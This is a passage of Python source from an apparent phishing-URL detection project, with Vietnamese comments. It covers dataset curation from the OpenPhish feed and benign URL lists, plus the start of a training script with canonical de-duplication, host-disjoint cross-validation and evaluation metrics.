    df = load_feedback_df(path)
    mask = (df["source"] == "user_feedback") & (df["status"] == "approved")
    return df.loc[mask, ["url", "sub_type", "saved_at"]].reset_index(drop=True)

#==================================================================================================
# PHẦN 9 — LÀM SẠCH & CÂN BẰNG DỮ LIỆU TẦNG 2 THEO MIỀN GỐC eTLD+1
# Tệp gốc: scripts/curate_layer2_data.py (207 dòng)
#==================================================================================================
"""Curate and balance data/layer2_dataset.csv with fresh live HTTPS phishing and minimal/login benign pages.

Addresses three data quality issues identified during auditing:
1. Over-concentration of a single malicious root domain (wcomhost.com = 73.5% of usable malicious rows).
2. Under-representation of modern HTTPS phishing pages with full HTML content.
3. Under-representation of lightweight static benign pages and legitimate login pages.

Safe-by-design: uses inspect_url_layer2() (SSRF dual-stack/pinned-IP protected, bounded HTML, no JS execution).
"""
# [đã khai báo ở đầu tệp] from __future__ import annotations

from concurrent.futures import ThreadPoolExecutor, as_completed
from pathlib import Path
import sys
from urllib.request import Request, urlopen

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

import pandas as pd

from src.features import canonicalize_url_for_ml, extract_registered_domain
from src.layer2_inspector import (
    LAYER2_FEATURE_NAMES,
    extract_layer2_feature_vector,
    inspect_url_layer2,
)

DATA_L2 = ROOT / "data/layer2_dataset.csv"
MAX_ROWS_PER_ROOT = 5

# Diverse lightweight static sites, technical docs, and legitimate login pages
# (strictly disjoint from BENIGN_OOD_CANDIDATES in scripts/train_and_eval.py).
DIVERSE_BENIGN_URLS: tuple[str, ...] = (
    # Lightweight / minimal HTML static pages (low script count, short HTML)
    "https://example.com/",
    "https://example.org/",
    "https://info.cern.ch/",
    "https://motherfuckingwebsite.com/",
    "https://bettermotherfuckingwebsite.com/",
    "https://lite.cnn.com/",
    "https://text.npr.org/",
    "https://68k.news/",
    "https://news.ycombinator.com/",
    "https://lobste.rs/",
    "https://paulgraham.com/",
    "https://danluu.com/",
    "https://jvns.ca/",
    "https://sqlite.org/",
    "https://www.lua.org/",
    "https://curl.se/",
    "https://git-scm.com/",
    "https://www.gnu.org/",
    "https://www.kernel.org/",
    "https://www.debian.org/",
    "https://www.freebsd.org/",
    "https://www.openbsd.org/",
    "https://www.ietf.org/",
    "https://www.w3.org/",
    "https://www.iana.org/",
    "https://httpbin.org/",
    "https://man7.org/linux/man-pages/",
    "https://en.cppreference.com/w/",
    "https://pypi.org/",
    "https://www.npmjs.com/",
    "https://crates.io/",
    "https://pkg.go.dev/",
    "https://docs.rs/",
    "https://peps.python.org/",
    "https://www.postgresql.org/",
    "https://redis.io/",
    "https://nginx.org/",
    "https://httpd.apache.org/",
    "https://www.openssl.org/",
    "https://letsencrypt.org/",
    # Legitimate login / authentication pages (teaches model that same-origin password forms are benign)
    "https://github.com/login",
    "https://gitlab.com/users/sign_in",
    "https://pypi.org/account/login/",
    "https://news.ycombinator.com/login",
    "https://stackoverflow.com/users/login",
    "https://en.wikipedia.org/w/index.php?title=Special:UserLogin",
    "https://bitbucket.org/account/signin/",
    "https://hub.docker.com/",
    "https://sourceforge.net/auth/",
    "https://archive.org/account/login",
    "https://codeberg.org/user/login",
    "https://launchpad.net/",
    "https://www.reddit.com/login/",
    "https://www.drupal.org/user/login",
    "https://wordpress.org/support/bb-login.php",
    "https://forums.debian.net/ucp.php?mode=login",
    "https://bugs.python.org/",
    "https://tracker.debian.org/",
    "https://www.openstreetmap.org/login",
    "https://www.goodreads.com/user/sign_in",
)


def fetch_openphish_feed(limit: int = 150) -> list[str]:
    """Fetch active phishing URLs from OpenPhish, keeping at most 1 URL per root domain."""
    urls: list[str] = []
    seen_roots: set[str] = set()
    try:
        req = Request("https://openphish.com/feed.txt", headers={"User-Agent": "Mozilla/5.0"})
        with urlopen(req, timeout=10) as resp:
            text = resp.read().decode("utf-8", errors="ignore")
        for line in text.splitlines():
            u = line.strip()
            if not u.startswith(("http://", "https://")):
                continue
            host = u.split("://", 1)[1].split("/", 1)[0].split("?", 1)[0].split(":")[0].lower().lstrip("www.")
            root = extract_registered_domain(host)
            if not root or root in seen_roots:
                continue
            seen_roots.add(root)
            urls.append(u)
            if len(urls) >= limit:
                break
    except Exception as exc:
        print(f"Warning: Could not fetch OpenPhish ({exc})")
    return urls


def inspect_batch(items: list[tuple[str, int]], timeout: float = 4.0) -> list[dict]:
    """Safely inspect URLs in parallel and return only usable HTTP 2xx + HTML feature rows."""
    rows: list[dict] = []

    def _one(url: str, label: int) -> dict | None:
        rep = inspect_url_layer2(url, timeout=timeout, ml_model=None, capture_html=False)
        if not rep.has_web_data:
            return None
        vec = extract_layer2_feature_vector(rep)
        rec = {name: float(val) for name, val in zip(LAYER2_FEATURE_NAMES, vec)}
        rec["url"] = url
        rec["y"] = int(label)
        return rec

    with ThreadPoolExecutor(max_workers=16) as pool:
        futs = [pool.submit(_one, u, y) for u, y in items]
        for fut in as_completed(futs):
            res = fut.result()
            if res is not None:
                rows.append(res)
    return rows


def cap_per_root_domain(df: pd.DataFrame, max_per_root: int = MAX_ROWS_PER_ROOT) -> pd.DataFrame:
    """Cap rows per (root_domain, y) so no single campaign dominates Layer 2."""
    df = df.copy()
    df["_canon"] = df["url"].astype(str).map(canonicalize_url_for_ml)
    df = df[df["_canon"] != ""].drop_duplicates(subset=["_canon"], keep="last")
    # Remove any canonical label conflicts
    nunique = df.groupby("_canon")["y"].nunique()
    conflicts = set(nunique[nunique > 1].index)
    df = df[~df["_canon"].isin(conflicts)].copy()

    def _root(u: str) -> str:
        s = str(u).strip()
        if "://" not in s:
            s = "http://" + s
        host = s.split("://", 1)[1].split("/", 1)[0].split("?", 1)[0].split("@")[-1].split(":")[0].lower()
        return extract_registered_domain(host.removeprefix("www."))

    df["_root"] = df["url"].map(_root)
    # Prioritize usable HTTP 2xx + rich HTML rows when capping each (root, y) group
    df["_usable"] = ((df["http_status_code"].between(200, 299)) & (df["html_length"] > 0)).astype(int)
    df = df.sort_values(["_usable", "html_length"], ascending=[False, False])
    capped = df.groupby(["_root", "y"], sort=False).head(max_per_root)
    cols = list(LAYER2_FEATURE_NAMES) + ["url", "y"]
    return capped[cols].reset_index(drop=True)


def main() -> None:
    existing = pd.read_csv(DATA_L2)
    existing_canons = set(existing["url"].astype(str).map(canonicalize_url_for_ml))
    print(f"Existing layer2_dataset.csv: {len(existing):,} rows")

    # Reserve last 60 OpenPhish URLs untouched for unseen Live OOD testing; use first 140 for L2 augmentation
    openphish_all = fetch_openphish_feed(limit=200)
    phish_candidates = [u for u in openphish_all[:140] if canonicalize_url_for_ml(u) not in existing_canons]
    benign_candidates = [u for u in DIVERSE_BENIGN_URLS if canonicalize_url_for_ml(u) not in existing_canons]

    print(f"Scanning {len(benign_candidates)} diverse benign + {len(phish_candidates)} live OpenPhish URLs...")
    new_rows = inspect_batch([(u, 0) for u in benign_candidates] + [(u, 1) for u in phish_candidates])
    new_df = pd.DataFrame(new_rows)
    n_new_b = int((new_df["y"] == 0).sum()) if not new_df.empty else 0
    n_new_m = int((new_df["y"] == 1).sum()) if not new_df.empty else 0
    print(f"Collected usable HTTP 2xx+HTML rows: +{n_new_b} benign, +{n_new_m} malicious")

    merged = pd.concat([existing, new_df], ignore_index=True) if not new_df.empty else existing
    curated = cap_per_root_domain(merged, max_per_root=MAX_ROWS_PER_ROOT)

    usable = curated[(curated["http_status_code"].between(200, 299)) & (curated["html_length"] > 0)]
    print(f"After root-domain cap (max {MAX_ROWS_PER_ROOT}/root): total={len(curated):,}, usable={len(usable):,}")
    print("Usable class counts:", usable["y"].value_counts().to_dict())
    print("Usable malicious median HTML:", int(usable[usable["y"] == 1]["html_length"].median()))
    print("Usable malicious HTML>=1000:", int((usable[usable["y"] == 1]["html_length"] >= 1000).sum()))
    print("Usable benign HTML<1000:", int((usable[usable["y"] == 0]["html_length"] < 1000).sum()))

    curated.to_csv(DATA_L2, index=False)
    print(f"Saved curated dataset -> {DATA_L2}")


if __name__ == "__main__":
    main()

#==================================================================================================
# PHẦN 10 — HUẤN LUYỆN CHÍNH, ROOT-DOMAIN GROUP-CV & ĐÁNH GIÁ TOÀN HỆ THỐNG
# Tệp gốc: scripts/train_and_eval.py (1303 dòng)
#==================================================================================================
"""QUY TRÌNH THỰC NGHIỆM CHUẨN KHOA HỌC (CANONICAL ZERO-CONFLICT, SCHEME-INVARIANT, 5-FOLD GROUP-CV, ZERO-LEAKAGE).

Nâng cấp toàn diện đạt chuẩn phản biện chặt chẽ:
1. Chuẩn hóa Canonical URL (bỏ scheme, www., hoa/thường, '/' thừa) trước khi khử trùng & cách ly 100% mâu thuẫn nhãn.
2. Tầng 1 bất biến hoàn toàn với giao thức http/https & hoa/thường (triệt tiêu shortcut scheme, giao SSL cho Tầng 2).
3. Chạy đủ 5-Fold StratifiedKFold vs 5-Fold StratifiedGroupKFold (Mean ± Std) cho cả 4 thuật toán (Random vs Host-Disjoint).
4. Hyperparameter Tuning (Group-CV nội bộ) + Threshold Tuning trên Validation (đúng slide ML.2 trang 10).
5. Đánh giá 5-Fold Group-CV trên các trang có HTTP 2xx và HTML, huấn luyện bộ tổng hợp trong từng fold.
6. Kiểm chứng thực tế ngoài đời trên tập Live OOD mới tinh (tự động lọc 0% trùng host với mọi dữ liệu cũ) và lưu CSV tái lập 100%.
"""

# [đã khai báo ở đầu tệp] from __future__ import annotations

from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
import json
import os
from pathlib import Path
import sys
import time
from urllib.parse import urlsplit, urlunsplit
from urllib.request import Request, urlopen

os.environ.setdefault("OMP_NUM_THREADS", "6")
os.environ.setdefault("OPENBLAS_NUM_THREADS", "6")

ROOT = Path(__file__).resolve().parents[1]
if not __package__:
    sys.path.insert(0, str(ROOT))

import joblib
import matplotlib
import numpy as np
import pandas as pd
from scipy.stats import chi2
from sklearn.decomposition import TruncatedSVD
from sklearn.ensemble import (
    ExtraTreesClassifier,
    HistGradientBoostingClassifier,
    RandomForestClassifier,
    VotingClassifier,
)
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.linear_model import LogisticRegression
from sklearn.metrics import (
    ConfusionMatrixDisplay,
    accuracy_score,
    average_precision_score,
    brier_score_loss,
    confusion_matrix,
    f1_score,
    precision_score,
    recall_score,
    roc_auc_score,
    roc_curve,
)
from sklearn.model_selection import StratifiedGroupKFold, StratifiedKFold, train_test_split
from sklearn.pipeline import FeatureUnion, Pipeline
from sklearn.preprocessing import FunctionTransformer, StandardScaler
from sklearn.tree import DecisionTreeClassifier

matplotlib.use("Agg")
import matplotlib.pyplot as plt  # noqa: E402

from src.features import (  # noqa: E402
    FEATURE_NAMES,
    URLLexicalTransformer,
    canonicalize_url_for_ml,
    cast_float32,
    extract_registered_domain,
    extract_url_features_batch,
    strip_scheme_for_tfidf,
)
from src.layer2_inspector import (  # noqa: E402
    DEFAULT_THRESHOLD, POLICY_VERSION, LAYER2_FEATURE_NAMES,
    combine_two_layers, verdict_level,
    estimate_rule_risk_from_layer2_row,
    inspect_url_layer2,
)
from src.evidence_models import URLDetector, WebDetector, host_weights, root_domain_weights
from src.feedback_pipeline import get_approved_user_feedback, write_model_manifest

DATA_OLD = ROOT / "data/phishing_site_urls.csv"
DATA_NEW = ROOT / "data/malicious_phish.csv"
DATA_FEEDBACK = ROOT / "data/feedback_urls.csv"
DATA_L2 = ROOT / "data/layer2_dataset.csv"
RANDOM_STATE = 42
OUT_DIR = ROOT / "outputs/clean_eval"
MODEL_DIR = ROOT / "models"

# Tập ứng viên web sạch đa dạng (VN & Quốc tế) — sẽ tự động lọc chỉ giữ host CHƯA TỪNG có trong bất kỳ dữ liệu nào!
BENIGN_OOD_CANDIDATES: list[tuple[str, str]] = [
    ("https://dichvucong.bocongan.gov.vn", "VN_Gov"),
    ("https://baochinhphu.vn", "VN_Gov"),
    ("https://sbv.gov.vn", "VN_Gov"),
    ("https://moh.gov.vn", "VN_Gov"),
    ("https://moet.gov.vn", "VN_Gov"),
    ("https://mof.gov.vn", "VN_Gov"),
    ("https://mic.gov.vn", "VN_Gov"),
    ("https://moj.gov.vn", "VN_Gov"),
    ("https://gdt.gov.vn", "VN_Gov"),
    ("https://customs.gov.vn", "VN_Gov"),
    ("https://baohiemxahoi.gov.vn", "VN_Gov"),
    ("https://vku.udn.vn", "VN_Edu"),
    ("https://hust.edu.vn", "VN_Edu"),
    ("https://uet.vnu.edu.vn", "VN_Edu"),
    ("https://hcmut.edu.vn", "VN_Edu"),
    ("https://uit.edu.vn", "VN_Edu"),
    ("https://ptit.edu.vn", "VN_Edu"),
    ("https://neu.edu.vn", "VN_Edu"),
    ("https://fpt.edu.vn", "VN_Edu"),
    ("https://dut.udn.vn", "VN_Edu"),
    ("https://vietcombank.com.vn", "VN_Bank"),
    ("https://bidv.com.vn", "VN_Bank"),
    ("https://techcombank.com.vn", "VN_Bank"),
    ("https://mbbank.com.vn", "VN_Bank"),
    ("https://vpbank.com.vn", "VN_Bank"),
    ("https://acb.com.vn", "VN_Bank"),
    ("https://sacombank.com.vn", "VN_Bank"),
    ("https://tpb.vn", "VN_Bank"),
    ("https://agribank.com.vn", "VN_Bank"),
    ("https://vietinbank.vn", "VN_Bank"),
    ("https://vnexpress.net", "VN_News"),
    ("https://tuoitre.vn", "VN_News"),
    ("https://thanhnien.vn", "VN_News"),
    ("https://dantri.com.vn", "VN_News"),
    ("https://vietnamnet.vn", "VN_News"),
    ("https://nhandan.vn", "VN_News"),
    ("https://vtv.vn", "VN_News"),
    ("https://vov.vn", "VN_News"),
    ("https://cafef.vn", "VN_News"),
    ("https://tinhte.vn", "VN_Tech"),
    ("https://viblo.asia", "VN_Tech"),
    ("https://topdev.vn", "VN_Tech"),
    ("https://tiki.vn", "VN_Ecom"),
    ("https://fptshop.com.vn", "VN_Ecom"),
    ("https://thegioididong.com", "VN_Ecom"),
    ("https://cellphones.com.vn", "VN_Ecom"),
    ("https://hasaki.vn", "VN_Ecom"),
    ("https://momo.vn", "VN_Fin"),
    ("https://zalopay.vn", "VN_Fin"),
    ("https://vnpay.vn", "VN_Fin"),
    ("https://huggingface.co", "Global_Tech"),
    ("https://pytorch.org", "Global_Tech"),
    ("https://scikit-learn.org", "Global_Tech"),
    ("https://streamlit.io", "Global_Tech"),
    ("https://fastapi.tiangolo.com", "Global_Tech"),
    ("https://docs.python.org", "Global_Tech"),
    ("https://rust-lang.org", "Global_Tech"),
    ("https://go.dev", "Global_Tech"),
    ("https://nodejs.org", "Global_Tech"),
    ("https://vitejs.dev", "Global_Tech"),
    ("https://tailwindcss.com", "Global_Tech"),
    ("https://supabase.com", "Global_Tech"),
    ("https://vercel.com", "Global_Tech"),
    ("https://netlify.com", "Global_Tech"),
    ("https://cloudflare.com", "Global_Tech"),
    ("https://linear.app", "Global_Tech"),
    ("https://notion.so", "Global_Tech"),
    ("https://figma.com", "Global_Tech"),
    ("https://anthropic.com", "Global_AI"),
    ("https://openai.com", "Global_AI"),
    ("https://deepmind.google", "Global_AI"),
    ("https://arxiv.org", "Global_Science"),
    ("https://kaggle.com", "Global_Science"),
    ("https://paperswithcode.com", "Global_Science"),
    ("https://nature.com", "Global_Science"),
    ("https://ieee.org", "Global_Science"),
    ("https://acm.org", "Global_Science"),
    ("https://coursera.org", "Global_Edu"),
    ("https://edx.org", "Global_Edu"),
    ("https://khanacademy.org", "Global_Edu"),
    ("https://mit.edu", "Global_Edu"),
    ("https://stanford.edu", "Global_Edu"),
    ("https://oxford.ac.uk", "Global_Edu"),
    ("https://theverge.com", "Global_News"),
    ("https://techcrunch.com", "Global_News"),
    ("https://arstechnica.com", "Global_News"),
    ("https://wired.com", "Global_News"),
    ("https://reuters.com", "Global_News"),
    ("https://apnews.com", "Global_News"),
    ("https://bloomberg.com", "Global_News"),
]


def normalize_host(url: str) -> str:
    s = str(url).strip()
    if "://" not in s:
        s = "http://" + s
    try:
        h = (urlsplit(s).hostname or "").lower().strip(".")
    except ValueError:
        h = s.split("://", 1)[-1].split("/", 1)[0].split("?", 1)[0].split("@")[-1].split(":")[0].lower().strip(".")
    return h[4:] if h.startswith("www.") else h


def normalize_root_domain(url_or_host: str) -> str:
    """Return registrable root domain (eTLD+1) to prevent subdomain leakage across CV folds."""
    h = normalize_host(url_or_host) if ("://" in str(url_or_host) or "/" in str(url_or_host)) else str(url_or_host).lower().strip(".")
    return extract_registered_domain(h, include_private=False)


def _ece_score(y_true: np.ndarray, probs: np.ndarray, n_bins: int = 10) -> float:
    bins = np.linspace(0.0, 1.0, n_bins + 1)
    ece = 0.0
    n = len(y_true)
    for lo, hi in zip(bins[:-1], bins[1:]):
        mask = (probs >= lo) & (probs < hi if hi < 1.0 else probs <= hi)
        if np.any(mask):
            ece += (np.sum(mask) / n) * abs(float(np.mean(y_true[mask])) - float(np.mean(probs[mask])))
    return round(float(ece), 4)


def _metrics(y_true: np.ndarray, probs: np.ndarray, threshold: float = 0.50) -> dict:
    pred = (probs >= threshold).astype(int)
    tn, fp, fn, tp = confusion_matrix(y_true, pred, labels=[0, 1]).ravel()
    return {
        "Accuracy": round(float(accuracy_score(y_true, pred)), 4),
        "Precision": round(float(precision_score(y_true, pred, zero_division=0)), 4),
        "Recall": round(float(recall_score(y_true, pred, zero_division=0)), 4),
        "F1_Score": round(float(f1_score(y_true, pred, zero_division=0)), 4),
        "ROC_AUC": round(float(roc_auc_score(y_true, probs)), 4) if len(np.unique(y_true)) == 2 else None,
        "PR_AUC": round(float(average_precision_score(y_true, probs)), 4) if len(np.unique(y_true)) == 2 else None,
        "Brier": round(float(brier_score_loss(y_true, probs)), 4),
        "ECE": _ece_score(y_true, probs),
        "TN": int(tn),
        "FP": int(fp),
        "FN": int(fn),
        "TP": int(tp),
    }


def _bootstrap_ci(y_true: np.ndarray, probs: np.ndarray, threshold: float = 0.50, n_boot: int = 1000, seed: int = RANDOM_STATE) -> dict:
    rng = np.random.default_rng(seed)
    pred = (probs >= threshold).astype(int)
    n = len(y_true)
    accs, f1s, recs = [], [], []
    for _ in range(n_boot):
        idx = rng.integers(0, n, size=n)
        yt = y_true[idx]
        yp = pred[idx]
        accs.append(accuracy_score(yt, yp))
        f1s.append(f1_score(yt, yp, zero_division=0))
        recs.append(recall_score(yt, yp, zero_division=0))
    return {
        "accuracy_ci95": [round(float(np.percentile(accs, 2.5)), 4), round(float(np.percentile(accs, 97.5)), 4)],
        "f1_ci95": [round(float(np.percentile(f1s, 2.5)), 4), round(float(np.percentile(f1s, 97.5)), 4)],
        "recall_ci95": [round(float(np.percentile(recs, 2.5)), 4), round(float(np.percentile(recs, 97.5)), 4)],
    }


def _mcnemar(y_true: np.ndarray, pred_a: np.ndarray, pred_b: np.ndarray) -> dict:
    ok_a = pred_a == y_true
    ok_b = pred_b == y_true
    b = int(np.sum(ok_a & ~ok_b))
    c = int(np.sum(~ok_a & ok_b))
    if b + c == 0:
        return {"a_better": b, "b_better": c, "chi2": 0.0, "p_value": 1.0}
    stat = ((abs(b - c) - 1) ** 2) / (b + c)
    return {"a_better": b, "b_better": c, "chi2": round(float(stat), 4), "p_value": float(chi2.sf(stat, df=1))}


def build_feature_union(max_tfidf: int = 6000, svd_dim: int = 80) -> FeatureUnion:
    return FeatureUnion(
        [
            ("lexical_23", Pipeline([("ext", URLLexicalTransformer()), ("scale", StandardScaler())])),
            (
                "char_svd",
                Pipeline(
                    [
                        ("norm", FunctionTransformer(strip_scheme_for_tfidf)),
                        ("tfidf", TfidfVectorizer(analyzer="char_wb", ngram_range=(3, 5), max_features=max_tfidf, sublinear_tf=True)),
                        ("svd", TruncatedSVD(n_components=svd_dim, random_state=RANDOM_STATE)),
                        ("scale", StandardScaler()),
                    ]
                ),
            ),
        ]
    )


def load_and_clean_canonical_data() -> tuple[pd.DataFrame, pd.DataFrame, set[str], dict]:
    """Bước 1: Chuẩn hóa Canonical URL trước khi phát hiện mâu thuẫn nhãn + Cô lập Host Tầng 2."""
    df_old = pd.read_csv(DATA_OLD).dropna(subset=["URL", "Label"]).copy()
    df_old["url"] = df_old["URL"].astype(str).str.strip()
    df_old["sub_type"] = df_old["Label"].astype(str).str.lower().str.strip().map({"good": "benign", "bad": "phishing"})
    df_old = df_old.dropna(subset=["sub_type"])[["url", "sub_type"]]
    df_old["y"] = (df_old["sub_type"] != "benign").astype(int)
    df_old["canon"] = df_old["url"].map(canonicalize_url_for_ml)

    df_new = pd.read_csv(DATA_NEW).dropna(subset=["url", "type"]).copy()
    df_new["url"] = df_new["url"].astype(str).str.strip()
    df_new["sub_type"] = df_new["type"].astype(str).str.lower().str.strip()
    df_new = df_new[df_new["sub_type"].isin(["benign", "phishing", "defacement", "malware"])][["url", "sub_type"]]
    df_new["y"] = (df_new["sub_type"] != "benign").astype(int)
    df_new["canon"] = df_new["url"].map(canonicalize_url_for_ml)

    # Hợp nhất nhãn người dùng ĐÃ ĐƯỢC DUYỆT (status='approved') từ vòng lặp Active Learning
    approved_fb = get_approved_user_feedback(DATA_FEEDBACK)
    n_approved_fb = 0
    if not approved_fb.empty:
        approved_fb = approved_fb.copy()
        approved_fb["url"] = approved_fb["url"].astype(str).str.strip()
        approved_fb["y"] = (approved_fb["sub_type"] != "benign").astype(int)
        approved_fb["canon"] = approved_fb["url"].map(canonicalize_url_for_ml)
        approved_fb = approved_fb[approved_fb["canon"] != ""][["url", "sub_type", "y", "canon"]]
        n_approved_fb = int(len(approved_fb))
        comb = pd.concat([df_old, df_new, approved_fb], ignore_index=True)
    else:
        comb = pd.concat([df_old, df_new], ignore_index=True)
    comb = comb[comb["canon"] != ""].reset_index(drop=True)
    raw_total_rows = int(len(comb))
    canon_nunique = comb.groupby("canon")["y"].nunique()
    conflict_canons = set(canon_nunique[canon_nunique > 1].index)

    # Thống kê riêng mâu thuẫn giữa 2 nguồn (để đối chiếu minh bạch)
    old_c = df_old.drop_duplicates(subset=["canon"])[["canon", "y"]]
    new_c = df_new.drop_duplicates(subset=["canon"])[["canon", "y"]]
    m = old_c.merge(new_c, on="canon", suffixes=("_old", "_new"))
    cross_conflicts = int((m["y_old"] != m["y_new"]).sum())

    df_clean = comb[~comb["canon"].isin(conflict_canons)].drop_duplicates(subset=["canon"], keep="last").reset_index(drop=True)
    df_clean["host"] = df_clean["url"].map(normalize_host)
    df_clean = df_clean[df_clean["host"] != ""].reset_index(drop=True)
    df_clean["root_domain"] = df_clean["host"].map(normalize_root_domain)

    # Kiểm toán host có cả nhãn 0 & 1 (vd shared hosting: blogspot, google sites...)
    host_label_nunique = df_clean.groupby("host")["y"].nunique()
    mixed_label_hosts = int((host_label_nunique > 1).sum())

    # Làm sạch tập Tầng 2 theo Canonical URL
    df_l2_raw = pd.read_csv(DATA_L2)
    df_l2_raw["canon"] = df_l2_raw["url"].astype(str).map(canonicalize_url_for_ml)
    l2_nunique = df_l2_raw.groupby("canon")["y"].nunique()
    l2_conflicts = set(l2_nunique[l2_nunique > 1].index)
    df_l2 = df_l2_raw[~df_l2_raw["canon"].isin(l2_conflicts)].drop_duplicates(subset=["canon"], keep="last").reset_index(drop=True)
    df_l2["host"] = df_l2["url"].map(normalize_host)
    df_l2 = df_l2[df_l2["host"] != ""].reset_index(drop=True)
    df_l2["root_domain"] = df_l2["host"].map(normalize_root_domain)
    # Cắt trần tối đa 5 mẫu mỗi (root_domain, y) để chống chi phối bởi 1 chiến dịch duy nhất
    df_l2["_usable"] = (df_l2["http_status_code"].between(200, 299) & (df_l2["html_length"] > 0)).astype(int)
    df_l2 = (
        df_l2.sort_values(["_usable", "html_length"], ascending=[False, False])
        .groupby(["root_domain", "y"], sort=False)
        .head(5)
        .drop(columns=["_usable"])
        .reset_index(drop=True)
    )

    # Cô lập 100% miền gốc (eTLD+1) thuộc Tầng 2 khỏi tập huấn luyện Tầng 1 (chống rò rỉ subdomain)
    l2_hosts = set(df_l2["host"])
    l2_roots = set(df_l2["root_domain"])
    rows_excluded_l2 = int((df_clean["host"].isin(l2_hosts) | df_clean["root_domain"].isin(l2_roots)).sum())
    df_l1_isolated = df_clean[~(df_clean["host"].isin(l2_hosts) | df_clean["root_domain"].isin(l2_roots))].reset_index(drop=True)

    all_known_hosts = set(df_clean["host"]) | l2_hosts | set(df_clean["root_domain"]) | l2_roots
    audit = {
        "raw_combined_rows": raw_total_rows,
        "old_canonical_unique": int(len(old_c)),
        "new_canonical_unique": int(len(new_c)),
        "overlap_canonical_between_sources": int(len(m)),
        "cross_source_canonical_conflicts": cross_conflicts,
        "total_canonical_conflicts_removed": int(len(conflict_canons)),
        "clean_canonical_urls": int(len(df_clean)),
        "clean_unique_hosts": int(df_clean["host"].nunique()),
        "mixed_label_shared_hosts": mixed_label_hosts,
        "clean_sub_type_counts": {str(k): int(v) for k, v in df_clean["sub_type"].value_counts().items()},
        "layer2_clean_rows": int(len(df_l2)),
        "layer2_canonical_conflicts_removed": int(len(l2_conflicts)),
        "layer2_unique_hosts": int(df_l2["host"].nunique()),
        "layer2_label_counts": {str(int(k)): int(v) for k, v in df_l2["y"].value_counts().items()},
        "l1_rows_excluded_for_zero_l2_host_overlap": rows_excluded_l2,
        "l1_isolated_pool_urls": int(len(df_l1_isolated)),
        "l1_isolated_unique_hosts": int(df_l1_isolated["host"].nunique()),
        "approved_user_feedback_merged": n_approved_fb,
    }
    return df_l1_isolated, df_l2, all_known_hosts, audit


def run_exp1_5fold_random_vs_host(df_pool: pd.DataFrame, sample_n: int = 60_000) -> tuple[pd.DataFrame, dict]:
    """Thí nghiệm 1: Chạy ĐỦ 5-FOLD (Mean ± Std) so sánh 4 thuật toán trên Random Split vs Host-Disjoint Split."""
    if len(df_pool) > sample_n:
        df_sub, _ = train_test_split(df_pool, train_size=sample_n, stratify=df_pool["sub_type"], random_state=RANDOM_STATE)
        df_sub = df_sub.reset_index(drop=True)
    else:
        df_sub = df_pool.reset_index(drop=True)

    urls = df_sub["url"]
    y = df_sub["y"].to_numpy(dtype=int)
    hosts = df_sub["root_domain"].to_numpy() if "root_domain" in df_sub.columns else df_sub["host"].to_numpy()

    def make_algos() -> dict[str, object]:
        return {
            "Logistic Regression": LogisticRegression(max_iter=500, class_weight="balanced", random_state=RANDOM_STATE),
            "Decision Tree": DecisionTreeClassifier(max_depth=18, min_samples_leaf=10, class_weight="balanced", random_state=RANDOM_STATE),
            "Random Forest (150 cây)": RandomForestClassifier(n_estimators=150, max_depth=22, min_samples_leaf=4, class_weight="balanced", n_jobs=-1, random_state=RANDOM_STATE),
            "HistGradientBoosting": HistGradientBoostingClassifier(max_iter=250, learning_rate=0.06, max_leaf_nodes=63, min_samples_leaf=20, class_weight="balanced", random_state=RANDOM_STATE),
        }

    regimes = [
        ("Random 5-Fold CV", StratifiedKFold(n_splits=5, shuffle=True, random_state=RANDOM_STATE), False),
        ("Host-Disjoint 5-Fold CV (0% trùng host)", StratifiedGroupKFold(n_splits=5, shuffle=True, random_state=RANDOM_STATE), True),
    ]

    overlap_stats = {}
    summary_rows = []
    for rname, splitter, is_group in regimes:
        splits = list(splitter.split(urls, y, groups=hosts)) if is_group else list(splitter.split(urls, y))
        overlaps = []
        fold_scores: dict[str, list[dict]] = {k: [] for k in make_algos()}
        for tr_i, te_i in splits:
            tr_h = set(hosts[tr_i])
            te_h = hosts[te_i]
            ov = sum(1 for h in te_h if h in tr_h)
            overlaps.append(100.0 * ov / len(te_i))
            if is_group:
                assert ov == 0, "Host overlap detected in Host-Disjoint 5-Fold CV!"

            fe = build_feature_union(max_tfidf=5000, svd_dim=64)
            X_tr = fe.fit_transform(urls.iloc[tr_i]).astype(np.float32)
            X_te = fe.transform(urls.iloc[te_i]).astype(np.float32)

            for aname, clf in make_algos().items():
                t0 = time.perf_counter()
                clf.fit(X_tr, y[tr_i])
                p = clf.predict_proba(X_te)[:, 1]
                m = _metrics(y[te_i], p)
                m["Train_Sec"] = round(time.perf_counter() - t0, 2)
                fold_scores[aname].append(m)

        overlap_stats[rname] = round(float(np.mean(overlaps)), 2)
        for aname, f_list in fold_scores.items():
            summary_rows.append(
                {
                    "Che_Do_Chia": rname,
                    "Thuat_Toan": aname,
                    "Acc_Mean_Std": f"{np.mean([d['Accuracy'] for d in f_list]):.4f} ± {np.std([d['Accuracy'] for d in f_list]):.4f}",
                    "Prec_Mean_Std": f"{np.mean([d['Precision'] for d in f_list]):.4f} ± {np.std([d['Precision'] for d in f_list]):.4f}",
                    "Rec_Mean_Std": f"{np.mean([d['Recall'] for d in f_list]):.4f} ± {np.std([d['Recall'] for d in f_list]):.4f}",
                    "F1_Mean_Std": f"{np.mean([d['F1_Score'] for d in f_list]):.4f} ± {np.std([d['F1_Score'] for d in f_list]):.4f}",
                    "AUC_Mean_Std": f"{np.mean([d['ROC_AUC'] for d in f_list]):.4f} ± {np.std([d['ROC_AUC'] for d in f_list]):.4f}",
                    "F1_Mean": round(float(np.mean([d["F1_Score"] for d in f_list])), 4),
                    "F1_Std": round(float(np.std([d["F1_Score"] for d in f_list])), 4),
                    "AUC_Mean": round(float(np.mean([d["ROC_AUC"] for d in f_list])), 4),
                    "Avg_Train_Sec": round(float(np.mean([d["Train_Sec"] for d in f_list])), 2),
                }
            )
    meta = {
        "sample_size": int(len(df_sub)),
        "n_folds": 5,
        "random_mean_host_overlap_pct": overlap_stats["Random 5-Fold CV"],
        "host_disjoint_mean_host_overlap_pct": overlap_stats["Host-Disjoint 5-Fold CV (0% trùng host)"],
    }
    return pd.DataFrame(summary_rows), meta


def reference_hosts(excluded):
    """Use only benign Tranco seeds, with no train, test, web or benchmark host overlap."""
    if not DATA_FEEDBACK.exists():
        return set()
    fb = pd.read_csv(DATA_FEEDBACK)
    if not {"url", "source", "sub_type"}.issubset(fb.columns):
        return set()
    good = (fb.source == "tranco") & (fb.sub_type == "benign")
